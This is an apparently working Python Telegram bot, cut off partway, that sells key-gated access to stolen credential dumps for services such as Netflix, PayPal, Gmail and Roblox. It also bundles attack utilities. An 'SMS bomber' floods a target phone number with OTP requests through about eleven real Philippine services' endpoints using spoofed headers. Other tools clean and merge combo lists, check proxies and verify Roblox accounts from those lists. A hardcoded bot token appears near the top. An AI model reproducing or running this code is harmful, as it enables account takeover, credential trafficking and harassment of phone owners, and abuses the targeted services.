import os
import random
import json
import datetime
import asyncio
import re
from pathlib import Path
import logging
from typing import Dict, List, Optional, Set
import mmap
from concurrent.futures import ThreadPoolExecutor
import zipfile

import zlib
import gzip
import lzma
import base64
import marshal
import hashlib
import time
import aiohttp
from asyncio_throttle import Throttler

from Crypto.Cipher import AES
from colorama import init, Fore, Back, Style

from telegram import Update, InputFile, InlineKeyboardMarkup, InlineKeyboardButton, ReplyKeyboardRemove, Message
from telegram.ext import (
    Application,
    CommandHandler,
    CallbackQueryHandler,
    CallbackContext,
    MessageHandler,
    filters,
    ConversationHandler
)
from telegram.error import BadRequest

import requests
import socket

init(autoreset=True)

TOKEN = "8616694445:AAFxdrCqi-4MBNLEJn7t0-nvRMeJwXFuT-U"
ADMIN_ID = 8109727428
KEY_PREFIX = "Kai-"
REQUIRED_CHANNEL = "@kaichannel23"

ACCESS_FILE = "access.json"
KEYS_FILE = "keys.json"
USER_DROPS_DIR = Path("userdrops")
LOGS_DIR = Path("Private")
GENERATED_DIR = Path("generated")
KEYWORD_STATS_FILE = "keyword_stats.json"
UPLOAD_DIR = Path("uploads")
TOOLS_DIR = Path("tools")

for directory in [USER_DROPS_DIR, LOGS_DIR, GENERATED_DIR, UPLOAD_DIR, TOOLS_DIR]:
    directory.mkdir(parents=True, exist_ok=True)

DATABASE_FILES = {
     "🎮 CODM": "garena.txt",
     "💥 ML": "ML.txt",
    "🎮 100082": "100082.txt",
    "💀 Gaslite": "gaslite.txt",
    "🛡️ Authgop": "Authgop.txt",
    "🔥 Mtacc": "Mtacc.txt",
    "💎 Valorant": "valorant.txt",
    "🔥 Genshin": "genshin.txt",
    "💰 Codashop": "codashop.txt",
    "👾 Roblox": "roblox.txt",
    "🎬 Netflix": "netflix.txt",
    "👾 Discord": "Discord.txt",
    "🎵 TikTok": "tiktok.txt",
    "🏆 SSO": "sso_garena.txt",
    "🎵 Spotify": "spotify.txt",
    " ✉ Hotmail": "hotmail.txt",
    "🪅 Lazada": "lazada.txt",
    "🧌 Minecraft": "minecraft.txt",
    "💲PayPal": "paypal.txt",
    "📷 Instagram": "instagram.txt",
    " ✉ Gmail": "gmail.txt",
    "🪼 HBOMAX": "hbomax.txt",
    "🛞 Facebook": "facebook.txt", 
    "💨 Steam": "steam.txt",
    " ❌ Xbox": "xbox.txt",
    "🫣 OnlyFans": "onlyfans.txt",
    "📍 Pinterest": "pinterest.txt",
}

USER_ACCESS = {}
USER_STATS = {}
ACCESS_KEYS = {}
USED_KEYS = set()
KEYWORD_STATS = {}
PENDING_KEYS = {}
AUTO_APPROVE_KEYS = True

MAX_RESULTS = 100
CHUNK_SIZE = 100 * 1024 * 1024
MAX_WORKERS = 50
CHECKER_LIMIT = 500

AWAITING_KEY_INPUT = set()
AWAITING_REVOKE_USER = set()
AWAITING_ANNOUNCEMENT = set()
AWAITING_KEY_DURATION = set()
AWAITING_DELETE_KEY = set()
AWAITING_FEEDBACK = set()
AWAITING_KEY_COUNT = set()
SMS_BOMBER_ACTIVE = set()
AWAITING_SMS_NUMBER = set()
AWAITING_SMS_AMOUNT = set()
AWAITING_PROXY_FILE = set()
AWAITING_PROXY_OUTPUT = set()
AWAITING_PROXY_TIMEOUT = set()
AWAITING_PROXY_THREADS = set()
AWAITING_SEARCH_KEYWORD = set()
AWAITING_SEARCH_LINES = set()
AWAITING_ROBLOX_FILE = set()
AWAITING_ROBLOX_ACTION = set()
AWAITING_UPLOAD_DATABASE = set()
AWAITING_UPLOAD_FILE = set()
AWAITING_UPLOAD_TARGET = set()
AWAITING_COMBO_FILE1 = set()
AWAITING_COMBO_FILE2 = set()
AWAITING_COMBO_OUTPUT = set()
AWAITING_URL_FILE = set()
AWAITING_URL_OUTPUT = set()
AWAITING_DUPLICATE_FILE = set()
AWAITING_DUPLICATE_OUTPUT = set()
AWAITING_LOOKUP_ROLE = set()
AWAITING_LOOKUP_ZONE = set()
AWAITING_TOOL_UPLOAD = set()
AWAITING_TOOL_NAME = set()
AWAITING_SPLIT_FILE = set()
AWAITING_SPLIT_LINES = set()
AWAITING_SPLIT_OUTPUT = set()

MAINTENANCE_MODE = False

USER_ROLES = {}
AWAITING_ROLE_USER_ID = set()
AWAITING_ROLE_SELECTION = {}

BOT_DISPLAY_NAME = "KAI VIP Searcher"
BOT_STATUS_MESSAGE = "Online & Ready to Serve!"

AES_KEY = b'kai0829'

USER_COOLDOWN = {}
COOLDOWN_SECONDS = 60
ACTIVE_SEARCHES = {}
ACTIVE_CHECKERS = {}

RED = '\033[91m'
GREEN = '\033[92m'
YELLOW = '\033[93m'
CYAN = '\033[96m'
PURPLE = '\033[95m'
RESET = '\033[0m'

LOOKUP_API_URL = "http://5.189.140.181:8010/lookup"

# ==================== CHANNEL VERIFICATION ====================
async def is_member_of_channel(user_id: int, context: CallbackContext) -> bool:
    """Check if user is a member of the required channel."""
    try:
        member = await context.bot.get_chat_member(
            chat_id=REQUIRED_CHANNEL,
            user_id=user_id
        )
        return member.status in ['member', 'administrator', 'creator']
    except Exception as e:
        logging.error(f"Channel verification error for {user_id}: {e}")
        return False

async def verify_and_start(update: Update, context: CallbackContext):
    """Verify channel membership before allowing access."""
    user_id = update.effective_user.id
    
    if user_id == ADMIN_ID:
        await start(update, context)
        return
    
    if await is_member_of_channel(user_id, context):
        await start(update, context)
    else:
        keyboard = InlineKeyboardMarkup([
            [InlineKeyboardButton("📢 Join Channel", url="https://t.me/kaichannel23")],
            [InlineKeyboardButton("🔄 Check Again", callback_data="check_membership")]
        ])
        
        await update.message.reply_text(
            "🔒 *Channel Verification Required!* 🔒\n\n"
            "Please join our official channel first to use this bot:\n"
            "👉 @kaichannel23\n\n"
            "After joining, click the button below to verify.",
            parse_mode="Markdown",
            reply_markup=keyboard
        )

async def check_membership_callback(update: Update, context: CallbackContext):
    """Handle the check membership callback."""
    query = update.callback_query
    await query.answer()
    
    user_id = query.from_user.id
    
    if user_id == ADMIN_ID:
        await query.message.edit_text("👑 Admin access granted!")
        await start(update, context)
        return
    
    if await is_member_of_channel(user_id, context):
        await query.message.edit_text(
            "✅ *Verification Successful!* ✅\n\n"
            "Welcome to the bot! You now have full access.",
            parse_mode="Markdown"
        )
        await start(update, context)
    else:
        await query.message.edit_text(
            "❌ *Not a member yet!* ❌\n\n"
            "Please join @kaichannel23 first, then click 'Check Again'.",
            parse_mode="Markdown",
            reply_markup=InlineKeyboardMarkup([
                [InlineKeyboardButton("📢 Join Channel", url="https://t.me/kaichannel23")],
                [InlineKeyboardButton("🔄 Check Again", callback_data="check_membership")]
            ])
        )

# ==================== TOOL FUNCTIONS ====================
def remove_urls_from_line(line: str) -> str:
    url_pattern = r'https?://[^\s]+|www\.[^\s]+'
    return re.sub(url_pattern, '', line).strip()

def remove_duplicates_from_list(lines: List[str]) -> List[str]:
    seen = set()
    unique_lines = []
    for line in lines:
        if line not in seen:
            seen.add(line)
            unique_lines.append(line)
    return unique_lines

def clean_and_process_lines(lines: List[str]) -> tuple:
    """Clean lines: remove URLs, duplicates, and empty lines."""
    # Remove empty lines
    lines = [line.strip() for line in lines if line.strip()]
    
    # Remove URLs
    cleaned_lines = []
    urls_removed = 0
    for line in lines:
        if '://' in line or 'www.' in line:
            clean_line = remove_urls_from_line(line)
            if clean_line:
                cleaned_lines.append(clean_line)
                urls_removed += 1
        else:
            cleaned_lines.append(line)
    
    # Remove duplicates
    unique_lines = remove_duplicates_from_list(cleaned_lines)
    duplicates_removed = len(cleaned_lines) - len(unique_lines)
    
    return unique_lines, urls_removed, duplicates_removed

def combine_combo_files(file1_lines: List[str], file2_lines: List[str]) -> List[str]:
    all_lines = file1_lines + file2_lines
    return remove_duplicates_from_list(all_lines)

def split_file_content(content: str, lines_per_file: int) -> List[str]:
    lines = content.split('\n')
    parts = []
    for i in range(0, len(lines), lines_per_file):
        part = '\n'.join(lines[i:i + lines_per_file])
        parts.append(part)
    return parts

# ==================== ACCESS FUNCTIONS ====================
def has_access(user_id):
    if user_id == ADMIN_ID:
        return True
    
    if MAINTENANCE_MODE:
        return False

    if user_id not in USER_ACCESS:
        return False
    
    if USER_ACCESS[user_id] is None:
        return True
    
    if USER_ACCESS[user_id] is not None:
        return USER_ACCESS[user_id] > datetime.datetime.now().timestamp()
    
    return False

def has_role(user_id: int, required_role: str) -> bool:
    return USER_ROLES.get(user_id) == required_role

def is_at_least_role(user_id: int, min_role: str) -> bool:
    role_hierarchy = {"user": 0, "reseller": 1, "owner": 2}
    user_role_level = role_hierarchy.get(USER_ROLES.get(user_id, "user"), 0)
    min_role_level = role_hierarchy.get(min_role, 0)
    return user_role_level >= min_role_level

def get_database_stats():
    stats = {}
    total_lines = 0
    
    for db_name, file_path in DATABASE_FILES.items():
        try:
            if os.path.exists(file_path):
                with open(file_path, 'r', encoding='utf-8', errors='ignore') as f:
                    line_count = sum(1 for line in f if line.strip())
                stats[db_name] = line_count
                total_lines += line_count
            else:
                stats[db_name] = 0
        except Exception as e:
            logging.error(f"Error reading {file_path}: {e}")
            stats[db_name] = 0
    
    return stats, total_lines

async def delete_generated_file(file_path):
    try:
        await asyncio.sleep(500)
        if os.path.exists(file_path):
            os.remove(file_path)
            logging.info(f"Deleted generated file: {file_path}")
    except Exception as e:
        logging.error(f"Error deleting file {file_path}: {e}")

# ==================== SEARCH FUNCTIONS ====================
def extract_credentials(line, keep_urls=True):
    if not line or len(line) < 5:
        return None

    if ':' not in line:
        return None

    parts = line.strip().split(':')
    if len(parts) < 2:
        return None

    user = parts[-2].strip()
    password = parts[-1].strip()

    if len(password) < 3 or ' ' in password or len(user) < 3:
        return None

    if '@' in user and '.' in user:
        return f"{user}:{password}"
    elif user.isalnum():
        return f"{user}:{password}"
    else:
        return None

async def turbo_search_file(keyword, file_path, keep_urls, cancel_event):
    results = set()
    keyword = keyword.lower().encode()
    try:
        with open(file_path, 'r+b') as f:
            file_size = os.path.getsize(file_path)
            with mmap.mmap(f.fileno(), file_size, access=mmap.ACCESS_READ) as mm:
                offset = 0
                while offset < file_size and not cancel_event.is_set():
                    chunk_end = min(offset + CHUNK_SIZE, file_size)
                    chunk = mm[offset:chunk_end]
                    
                    pos = 0
                    while True:
                        if cancel_event.is_set():
                            return results
                            
                        pos = chunk.find(keyword, pos)
                        if pos == -1:
                            break
                            
                        line_start = chunk.rfind(b'\n', 0, pos) + 1
                        line_end = chunk.find(b'\n', pos)
                        line = chunk[line_start:line_end].decode('utf-8', errors='ignore')
                        
                        creds = extract_credentials(line, keep_urls)
                        if creds:
                            results.add(creds)
                            if len(results) >= MAX_RESULTS * 2:
                                return results
                                
                        pos += len(keyword)
                    offset = chunk_end
    except Exception as e:
        logging.error(f"Error processing {file_path}: {e}")
    return results

async def mega_parallel_search(keyword, keep_urls, cancel_event):
    files = list(Path(LOGS_DIR).glob('*.txt'))
    results = set()
    
    batch_size = MAX_WORKERS
    for i in range(0, len(files), batch_size):
        if cancel_event.is_set():
            return []
            
        batch = files[i:i + batch_size]
        tasks = [turbo_search_file(keyword.lower(), str(file), keep_urls, cancel_event) for file in batch]
        batch_results = await asyncio.gather(*tasks, return_exceptions=True)
        
        for result in batch_results:
            if isinstance(result, Exception):
                logging.error(f"Search error: {result}")
                continue
            if result:
                results.update(result)
                if len(results) >= MAX_RESULTS * 2:
                    return list(results)
    
    return list(results)

# ==================== SMS BOMBER CLASS ====================
class SMSBomber:
    def __init__(self):
        self.success_count = 0
        self.fail_count = 0
        self.throttler = Throttler(rate_limit=10, period=1)
    
    def random_string(self, length):
        chars = 'abcdefghijklmnopqrstuvwxyz0123456789'
        return ''.join(random.choice(chars) for _ in range(length))
    
    def normalize_phone_number(self, phone):
        phone = phone.replace(' ', '').replace('-', '')
        
        if phone.startswith('0'):
            return '+63' + phone[1:]
        elif phone.startswith('63') and not phone.startswith('+63'):
            return '+' + phone
        elif not phone.startswith('+63') and len(phone) == 10:
            return '+63' + phone
        elif not phone.startswith('+'):
            return '+63' + phone
        
        return phone
    
    def format_number(self, number):
        if number.startswith('+63'):
            return number
        elif number.startswith('09'):
            return '+63' + number[2:]
        elif number.startswith('9'):
            return '+63' + number
        return number
    
    def validate_number(self, number):
        clean_number = number.replace(' ', '')
        patterns = [
            r'^09\d{9}$',
            r'^9\d{9}$', 
            r'^\+639\d{9}$'
        ]
        import re
        for pattern in patterns:
            if re.match(pattern, clean_number):
                return True
        return False
    
    async def send_request(self, session, method, url, headers=None, data=None, json_data=None, timeout=10):
        try:
            async with self.throttler:
                if method.upper() == 'POST':
                    if json_data:
                        async with session.post(url, headers=headers, json=json_data, timeout=timeout) as response:
                            return response.status in [200, 201, 202]
                    else:
                        async with session.post(url, headers=headers, data=data, timeout=timeout) as response:
                            return response.status in [200, 201, 202]
                else:
                    async with session.get(url, headers=headers, timeout=timeout) as response:
                        return response.status == 200
        except Exception as e:
            return False
    
    async def send_ezloan(self, session, number_to_send):
        headers = {
            'User-Agent': 'okhttp/4.9.2',
            'Accept': 'application/json',
            'Accept-Encoding': 'gzip',
            'Content-Type': 'application/json',
            'imei': 'e933e51d8c994b05b5a0d523c84f8287',
            'device': 'android',
            'buildtype': 'release',
            'brand': 'POCO',
            'model': '2207117BPG',
            'manufacturer': 'Xiaomi',
            'source': 'EZLOAN',
            'channel': 'GooglePlay_Blue',
            'appversion': '2.0.4',
            'appversioncode': '2000402',
            'version': '2.0.4',
            'versioncode': '2000401',
            'sysversion': '15',
            'sysversioncode': '35',
            'customerid': '',
            'businessid': 'EZLOAN',
            'phone': '',
            'appid': 'EZLOAN',
            'authorization': '',
            'blackbox': 'qGPG61760445001tnR5bweVKGe',
        }
        
        json_data = {
            "businessId": "EZLOAN",
            "contactNumber": number_to_send,
            "appsflyerIdentifier": "1760444943092-3966994042140191452"
        }
        
        return await self.send_request(session, 'POST', 
                                     'https://gateway.ezloancash.ph/security/auth/otp/request',
                                     headers=headers, json_data=json_data)
    
    async def send_xpress(self, session, number_to_send, i):
        formatted_num = self.format_number(number_to_send)
        fingerprint_visitor_id = "TPt0yCuOFim3N3rzvrL1"
        fingerprint_request_id = "1757149666261.Rr1VvG"
        
        json_data = {
            "FirstName": "user",
            "LastName": "test",
            "Email": f"user{int(time.time())}_{i}@gmail.com",
            "Phone": formatted_num,
            "Password": "Pass1234",
            "ConfirmPassword": "Pass1234",
            "FingerprintVisitorId": fingerprint_visitor_id,
            "FingerprintRequestId": fingerprint_request_id,
        }
        
        headers = {
            "User-Agent": "Dalvik/2.1.0",
            "Content-Type": "application/json",
        }
        
        return await self.send_request(session, 'POST',
                                     "https://api.xpress.ph/v1/api/XpressUser/CreateUser/SendOtp",
                                     headers=headers, json_data=json_data)
    
    async def send_abenson(self, session, number_to_send):
        data = f"contact_no={number_to_send}&login_token=undefined"
        
        headers = {
            'User-Agent': 'okhttp/4.9.0',
            'Content-Type': 'application/x-www-form-urlencoded',
        }
        
        return await self.send_request(session, 'POST',
                                     'https://api.mobile.abenson.com/api/public/membership/activate_otp',
                                     headers=headers, data=data)
    
    async def send_excellent_lending(self, session, number_to_send):
        coordinates = [
            {'lat': '14.5995', 'long': '120.9842'},
            {'lat': '14.6760', 'long': '121.0437'},
            {'lat': '14.8648', 'long': '121.0418'}
        ]
        user_agents = [
            'okhttp/4.12.0',
            'okhttp/4.9.2',
            'Dart/3.6 (dart:io)',
        ]
        
        coord = random.choice(coordinates)
        agent = random.choice(user_agents)
        
        json_data = {
            "domain": number_to_send,
            "cat": "login",
            "previous": False,
            "financial": "efe35521e51f924efcad5d61d61072a9"
        }
        
        headers = {
            'User-Agent': agent,
            'Content-Type': 'application/json; charset=utf-8',
            'x-latitude': coord['lat'],
            'x-longitude': coord['long']
        }
        
        return await self.send_request(session, 'POST',
                                     'https://api.excellenteralending.com/dllin/union/rehabilitation/dock',
                                     headers=headers, json_data=json_data)
    
    async def send_fortune_pay(self, session, number_to_send):
        json_data = {
            "deviceId": 'c31a9bc0-652d-11f0-88cf-9d4076456969',
            "deviceType": 'GOOGLE_PLAY',
            "companyId": '4bf735e97269421a80b82359e7dc2288',
            "dialCode": '+63',
            "phoneNumber": number_to_send.replace('+63', '').lstrip('0')
        }
        
        headers = {
            'User-Agent': 'Dart/3.6 (dart:io)',
            'Content-Type': 'application/json',
            'app-type': 'GOOGLE_PLAY',
            'authorization': 'Bearer',
            'app-version': '4.3.5',
            'signature': 'edwYEFomiu5NWxkILnWePMektwl9umtzC+HIcE1S0oY=',
            'timestamp': str(int(time.time() * 1000)),
            'nonce': f"{self.random_string(10)}-{int(time.time() * 1000)}"
        }
        
        return await self.send_request(session, 'POST',
                                     'https://api.fortunepay.com.ph/customer/v2/api/public/service/customer/register',
                                     headers=headers, json_data=json_data)
    
    async def send_wemove(self, session, number_to_send):
        json_data = {
            "phone_country": '+63',
            "phone_no": number_to_send.replace('+63', '').lstrip('0')
        }
        
        headers = {
            'User-Agent': 'okhttp/4.9.3',
            'Content-Type': 'application/json',
            'xuid_type': 'user',
            'source': 'customer',
            'authorization': 'Bearer'
        }
        
        return await self.send_request(session, 'POST',
                                     'https://api.wemove.com.ph/auth/users',
                                     headers=headers, json_data=json_data)
    
    async def send_lbc(self, session, number_to_send):
        data = {
            "verification_type": 'mobile',
            "client_email": f"{self.random_string(8)}@gmail.com",
            "client_contact_code": '+63',
            "client_contact_no": number_to_send.replace('+63', '').lstrip('0'),
            "app_log_uid": self.random_string(16),
        }
        
        form_data = "&".join([f"{k}={v}" for k, v in data.items()])
        
        headers = {
            'User-Agent': 'Dart/2.19 (dart:io)',
            'Content-Type': 'application/x-www-form-urlencoded',
        }
        
        return await self.send_request(session, 'POST',
                                     'https://lbcconnect.lbcapps.com/lbcconnectAPISprint2BPSGC/AClientThree/processInitRegistrationVerification',
                                     headers=headers, data=form_data)
    
    async def send_pickup_coffee(self, session, number_to_send):
        user_agents = ['okhttp/4.12.0', 'okhttp/4.9.2', 'Dart/3.6 (dart:io)']
        formatted_num = self.format_number(number_to_send)
        
        json_data = {
            "mobile_number": formatted_num,
            "login_method": 'mobile_number'
        }
        
        headers = {
            'User-Agent': random.choice(user_agents),
            'Content-Type': 'application/json',
        }
        
        return await self.send_request(session, 'POST',
                                     'https://production.api.pickup-coffee.net/v2/customers/login',
                                     headers=headers, json_data=json_data)
    
    async def send_honey_loan(self, session, number_to_send):
        json_data = {
            "phone": number_to_send,
            "is_rights_block_accepted": 1
        }
        
        headers = {
            'User-Agent': 'Mozilla/5.0 (Linux; Android 15)',
            'Content-Type': 'application/json',
        }
        
        return await self.send_request(session, 'POST',
                                     'https://api.honeyloan.ph/api/client/registration/step-one',
                                     headers=headers, json_data=json_data)
    
    async def send_komo_ph(self, session, number_to_send):
        json_data = {
            "mobile": number_to_send,
            "transactionType": 6
        }
        
        headers = {
            'Content-Type': 'application/json',
            'Signature': 'ET/C2QyGZtmcDK60Jcavw2U+rhHtiO/HpUTT4clTiISFTIshiM58ODeZwiLWqUFo51Nr5rVQjNl6Vstr82a8PA==',
            'Ocp-Apim-Subscription-Key': 'cfde6d29634f44d3b81053ffc6298cba'
        }
        
        return await self.send_request(session, 'POST',
                                     'https://api.komo.ph/api/otp/v5/generate',
                                     headers=headers, json_data=json_data)
    
    async def send_s5_otp(self, session, number_to_send):
        try:
            normalized_phone = self.normalize_phone_number(number_to_send)
            
            headers = {
                'accept': 'application/json, text/plain, */*',
                'accept-language': 'en',
                'content-type': 'multipart/form-data; boundary=----WebKitFormBoundary4wi4VH3ZsWtBXCct',
                'origin': 'https://www.s5.com',
                'referer': 'https://www.s5.com/',
                'sec-ch-ua': '"Chromium";v="127", "Not)A;Brand";v="99", "Microsoft Edge Simulate";v="127", "Lemur";v="127"',
                'sec-ch-ua-mobile': '?1',
                'sec-ch-ua-platform': '"Android"',
                'sec-fetch-dest': 'empty',
                'sec-fetch-mode': 'cors',
                'sec-fetch-site': 'same-site',
                'user-agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/127.0.0.0 Mobile Safari/537.36',
                'x-api-type': 'external',
                'x-locale': 'en',
                'x-public-api-key': 'd6a6d988-e73e-4402-8e52-6df554cbfb35',
                'x-timezone-offset': '480'
            }

            body = f"------WebKitFormBoundary4wi4VH3ZsWtBXCct\r\nContent-Disposition: form-data; name=\"phone_number\"\r\n\r\n{normalized_phone}\r\n------WebKitFormBoundary4wi4VH3ZsWtBXCct--\r\n"

            return await self.send_request(session, 'POST',
                                         'https://api.s5.com/player/api/v1/otp/request',
                                         headers=headers, data=body)
        except Exception:
            return False
    
    async def execute_attack(self, number_to_send, amount, update: Update, context: CallbackContext):
        message = await update.effective_message.reply_text("🚀 Starting SMS bomb attack...")
        
        connector = aiohttp.TCPConnector(limit=100, limit_per_host=20)
        timeout = aiohttp.ClientTimeout(total=30)
        
        async with aiohttp.ClientSession(connector=connector, timeout=timeout) as session:
            for i in range(1, amount + 1):
                tasks = []

                await message.edit_text(f"📱 SMS Bomb Attack in Progress\n\nBatch: `{i}/{amount}`\nTarget: `{number_to_send}`\n\n*Processing requests...*")

                tasks.append(self.send_ezloan(session, number_to_send))
                tasks.append(self.send_xpress(session, number_to_send, i))
                tasks.append(self.send_abenson(session, number_to_send))
                tasks.append(self.send_excellent_lending(session, number_to_send))
                tasks.append(self.send_fortune_pay(session, number_to_send))
                tasks.append(self.send_wemove(session, number_to_send))
                tasks.append(self.send_lbc(session, number_to_send))
                tasks.append(self.send_pickup_coffee(session, number_to_send))
                tasks.append(self.send_honey_loan(session, number_to_send))
                tasks.append(self.send_komo_ph(session, number_to_send))
                tasks.append(self.send_s5_otp(session, number_to_send))

                results = await asyncio.gather(*tasks, return_exceptions=True)
                
                successful = sum(1 for result in results if result is True)
                failed = len(tasks) - successful
                
                self.success_count += successful
                self.fail_count += failed
                
                await message.edit_text(
                    f"📱 SMS Bomb Attack in Progress\n\n"
                    f"Batch: `{i}/{amount}`\n"
                    f"Target: `{number_to_send}`\n\n"
                    f"✅ Success: `{successful}`\n"
                    f"❌ Failed: `{failed}`\n"
                    f"📊 Total: `{self.success_count + self.fail_count}`"
                )
                
                delay = random.uniform(1, 3)
                await asyncio.sleep(delay)
        
        await message.edit_text(
            f"🎉 SMS Bomb Attack Completed! 🎉\n\n"
            f"📱 Target: `{number_to_send}`\n"
            f"🔄 Batches: `{amount}`\n\n"
            f"📊 Final Results:\n"
            f"✅ Successful: `{self.success_count}`\n"
            f"❌ Failed: `{self.fail_count}`\n"
            f"📈 Success Rate: `{(self.success_count/(self.success_count + self.fail_count)*100):.1f}%`\n\n"
            f"⚡ *Attack completed successfully!*"
        )

# ==================== PROXY CHECKER CLASS ====================
class ProxyChecker:
    def __init__(self):
        self.working_proxies = []
        self.total_checked = 0
        
    def validate_proxy(self, proxy):
        try:
            if '://' in proxy:
                protocol, address = proxy.split('://')
            else:
                protocol = 'http'
                address = proxy
            
            ip, port = address.split(':')
            socket.inet_aton(ip)
            if not (1 <= int(port) <= 65535):
                return False
            return True
        except (ValueError, socket.error):
            return False

    def check_proxy(self, proxy, timeout=15):
        test_urls = [
            ('http://httpbin.org/ip', True),
            ('https://api.ipify.org?format=json', True),
            ('http://www.google.com', False)
        ]
        
        headers = {
            'User-Agent': 'Mozilla/5.0 (Android 13; Mobile)',
            'Accept-Language': 'en-US,en;q=0.9'
        }
        
        try:
            protocol = 'http'
            if '://' in proxy:
                protocol, proxy_addr = proxy.split('://')
                protocol = protocol.lower()
            else:
                proxy_addr = proxy
            
            if not self.validate_proxy(proxy):
                return None
            
            proxies = {}
            if protocol in ['http', 'https']:
                proxies = {
                    'http': f'http://{proxy_addr}',
                    'https': f'http://{proxy_addr}'
                }
            elif protocol in ['socks4', 'socks5']:
                proxies = {
                    'http': f'{protocol}://{proxy_addr}',
                    'https': f'{protocol}://{proxy_addr}'
                }
            else:
                return None
            
            success = 0
            external_ip = None
            total_latency = 0
            
            for url, check_ip in test_urls:
                try:
                    start = time.time()
                    response = requests.get(
                        url,
                        proxies=proxies,
                        headers=headers,
                        timeout=timeout
                    )
                    latency = time.time() - start
                    total_latency += latency
                    
                    if response.status_code == 200:
                        if check_ip:
                            current_ip = response.json().get('ip', '')
                            if not external_ip:
                                external_ip = current_ip
                            elif current_ip != external_ip:
                                return None
                        success += 1
                except:
                    continue
            
            if success >= 2:
                avg_latency = total_latency / success
                return {
                    'proxy': f'{protocol}://{proxy_addr}',
                    'protocol': protocol.upper(),
                    'latency': round(avg_latency, 2),
                    'ip': external_ip
                }
        except Exception as e:
            return None
        
        return None

    async def check_proxies_async(self, proxies_list, timeout=15, workers=10, update=None, context=None):
        self.working_proxies = []
        self.total_checked = len(proxies_list)
        
        if update and context:
            progress_msg = await update.effective_message.reply_text(
                f"🛡️ Proxy Checker Started 🛡️\n\n"
                f"• Total proxies: `{len(proxies_list)}`\n"
                f"• Timeout: `{timeout}s`\n"
                f"• Threads: `{workers}`\n"
                f"• Status: `Starting...`",
                parse_mode="Markdown"
            )
        
        checked_count = 0
        
        def check_single_proxy(proxy):
            nonlocal checked_count
            result = self.check_proxy(proxy, timeout)
            checked_count += 1
            return result
        
        try:
            with ThreadPoolExecutor(max_workers=workers) as executor:
                futures = {executor.submit(check_single_proxy, proxy): proxy for proxy in proxies_list}
                
                for future in futures:
                    try:
                        result = future.result()
                        if result:
                            self.working_proxies.append(result)
                        
                        if checked_count % 10 == 0 and update and context:
                            try:
                                await progress_msg.edit_text(
                                    f"🛡️ Proxy Checker Progress 🛡️\n\n"
                                    f"• Checked: `{checked_count}/{len(proxies_list)}`\n"
                                    f"• Working: `{len(self.working_proxies)}`\n"
                                    f"• Success rate: `{(len(self.working_proxies)/checked_count*100):.1f}%`\n"
                                    f"• Status: `Running...`",
                                    parse_mode="Markdown"
                                )
                            except:
                                pass
                                
                    except Exception as e:
                        continue
                        
        except Exception as e:
            if update and context:
                await progress_msg.edit_text(f"❌ Proxy Checker Error\n\nError: `{str(e)}`", parse_mode="Markdown")
            return False
        
        if update and context:
            await progress_msg.edit_text(
                f"✅ Proxy Checker Complete ✅\n\n"
                f"• Total checked: `{len(proxies_list)}`\n"
                f"• Working proxies: `{len(self.working_proxies)}`\n"
                f"• Success rate: `{(len(self.working_proxies)/len(proxies_list)*100):.1f}%`\n"
                f"• Status: `Finished`",
                parse_mode="Markdown"
            )
        
        return True

# ==================== ROBLOX CHECKER CLASS ====================
class RobloxChecker:
    def __init__(self):
        self.checked_count = 0
        self.valid_accounts = 0
        
    def parse_date(self, date_str):
        formats = ["%Y-%m-%dT%H:%M:%S.%fZ", "%Y-%m-%dT%H:%M:%SZ"]
        for fmt in formats:
            try:
                return datetime.datetime.strptime(date_str, fmt).strftime("%Y-%m-%d")
            except ValueError:
                continue
        return "Unknown Date"
    
    def get_roblox_user_info(self, username, password):
        try:
            user_lookup_url = "https://users.roblox.com/v1/usernames/users"
            response = requests.post(user_lookup_url, json={"usernames": [username]})
            response.raise_for_status()
            
            user_data = response.json().get("data", [])
            if not user_data:
                return {"status": "invalid", "error": "User not found"}
                
            user_data = user_data[0]
            user_id = user_data["id"]

            profile_response = requests.get(f"https://users.roblox.com/v1/users/{user_id}")
            profile_response.raise_for_status()
            profile = profile_response.json()

            friends_response = requests.get(f"https://friends.roblox.com/v1/users/{user_id}/friends/count")
            friends_count = friends_response.json().get("count", 0) if friends_response.status_code == 200 else 0

            followers_response = requests.get(f"https://friends.roblox.com/v1/users/{user_id}/followers/count")
            followers_count = followers_response.json().get("count", 0) if followers_response.status_code == 200 else 0

            badges_response = requests.get(f"https://badges.roblox.com/v1/users/{user_id}/badges?limit=100")
            badges_count = len(badges_response.json().get("data", [])) if badges_response.status_code == 200 else 0

            groups_response = requests.get(f"https://groups.roblox.com/v1/users/{user_id}/groups/roles")
            groups_count = len(groups_response.json().get("data", [])) if groups_response.status_code == 200 else 0

            collectibles_response = requests.get(f"https://inventory.roblox.com/v1/users/{user_id}/assets/collectibles?limit=10")
            collectibles_count = len(collectibles_response.json().get("data", [])) if collectibles_response.status_code == 200 else 0

            return {
                "status": "valid",
                "USER": username,
                "PASS": password,
                "UserID": user_id,
                "Username": profile.get("name"),
                "DisplayName": profile.get("displayName"),
                "ProfileURL": f"https://www.roblox.com/users/{user_id}/profile",
                "Description": profile.get("description", "N/A")[:100] + "..." if len(profile.get("description", "")) > 100 else profile.get("description", "N/A"),
                "IsBanned": profile.get("isBanned", False),
                "AccountAgeDays": profile.get("age", "N/A"),
                "JoinDate": self.parse_date(profile.get("created", "")),
                "BadgeCount": badges_count,
                "CollectibleCount": collectibles_count,
                "GroupCount": groups_count,
                "FriendCount": friends_count,
                "FollowerCount": followers_count,
                "AvatarURL": f"https://thumbnails.roblox.com/v1/users/avatar-headshot?userIds={user_id}&size=150x150&format=Png"
            }

        except Exception as e:
            return {"status": "error", "error": str(e)}
    
    async def check_accounts(self, accounts_list, update: Update, context: CallbackContext):
        self.checked_count = 0
        self.valid_accounts = 0
        results = []
        
        progress_msg = await update.effective_message.reply_text(
            "🎮 Starting Roblox Account Checker...\n\n"
            f"• Total accounts: `{len(accounts_list)}`\n"
            f"• Checked: `0`\n"
            f"• Valid: `0`\n"
            f"• Status: `Starting...`",
            parse_mode="Markdown"
        )
        
        for i, account in enumerate(accounts_list):
            if len(account.split(':')) >= 2:
                username = account.split(':')[0].strip()
                password = account.split(':')[1].strip()
                
                result = self.get_roblox_user_info(username, password)
                self.checked_count += 1
                
                if result.get("status") == "valid":
                    self.valid_accounts += 1
                    results.append(result)
                
                if self.checked_count % 10 == 0 or self.checked_count == len(accounts_list):
                    try:
                        await progress_msg.edit_text(
                            "🎮 Roblox Account Checker Progress 🎮\n\n"
                            f"• Total accounts: `{len(accounts_list)}`\n"
                            f"• Checked: `{self.checked_count}`\n"
